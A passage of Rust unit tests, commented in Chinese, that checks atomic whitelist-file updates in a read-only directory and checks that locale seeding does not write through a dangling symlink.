    // set 被換掉；走暫存檔則在目錄裡新建檔那一步就失敗。
    #[cfg(unix)]
    #[test]
    fn update_roots_in_readonly_dir_keeps_old_file_and_set() {
        use std::os::unix::fs::PermissionsExt;

        let base = fresh_test_dir("update_roots_in_readonly_dir_keeps_old_file_and_set");
        let dir = base.join("data");
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("codex_roots.json");
        let old = "[\"舊的冊\"]";
        std::fs::write(&path, old).unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644)).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o555)).unwrap();
        let mut set = HashSet::from([base.join("codex-a")]);
        let before = set.clone();

        let result = update_roots(&mut set, &path, |s| {
            s.insert(base.join("codex-new"));
        });
        let after = std::fs::read_to_string(&path);
        // 對照組：確認前提成立——白名單檔在唯讀目錄裡仍可開來寫，直接寫確實會得逞。
        // 只開不寫，不改內容。
        let target_writable = std::fs::OpenOptions::new().append(true).open(&path).is_ok();

        // 先把權限改回來再列目錄、清理；斷言放在清理之後，斷言失敗時也不會在暫存目錄留下唯讀殘骸。
        let _ = std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755));
        let names = list_file_names(&dir);
        let _ = std::fs::remove_dir_all(&base);

        assert!(target_writable, "前提不成立：白名單檔本身不可寫，這條測不出退回直接寫");
        assert!(result.is_err(), "唯讀目錄裡建不了暫存檔，應回 Err");
        assert_eq!(set, before, "寫入失敗後記憶體裡的白名單被改動");
        assert_eq!(after.expect("讀不到白名單檔"), old, "白名單檔內容被改動");
        assert_eq!(names, ["codex_roots.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 守「種子不跟著 symlink 寫到別處」。語言包與主題目錄是使用者可寫的（UI 有開資料夾入口），
    // 種子檔名的位置可能是一個 dangling symlink。exists() 會跟隨 symlink，對 dangling 的回
    // false，所以快速路徑擋不住；若 seed_missing 退回直接 std::fs::write，寫入會跟著 symlink
    // 在目錄外建出它指向的檔，這條就會紅。publish_new 的 hard_link 不跟隨目的地的 symlink：
    // 名字已被占用就回 AlreadyExists，seed_missing 當成跳過。
    #[cfg(unix)]
    #[test]
    fn seed_missing_does_not_write_through_dangling_symlink() {
        let base = fresh_test_dir("seed_missing_does_not_write_through_dangling_symlink");
        let dir = base.join("locales");
        std::fs::create_dir_all(&dir).unwrap();
        let elsewhere = base.join("elsewhere.json");
        let link = dir.join("en.json");
        std::os::unix::fs::symlink(&elsewhere, &link).unwrap();

        let errors = seed_missing(&dir, &[("en.json", "{\"greeting\": \"內建\"}")]);
        let leaked = elsewhere.exists();
        let link_target = std::fs::read_link(&link);
        let names = list_file_names(&dir);
        let _ = std::fs::remove_dir_all(&base);

        assert!(!leaked, "種子跟著 symlink 寫到了目錄外");
        assert!(errors.is_empty(), "名字已被 symlink 占用應算跳過，不算失敗，實際: {errors:?}");
        assert_eq!(
            link_target.expect("symlink 不見了或被換成一般檔"),
            elsewhere,
            "symlink 被改動"
        );
        assert_eq!(names, ["en.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }
}
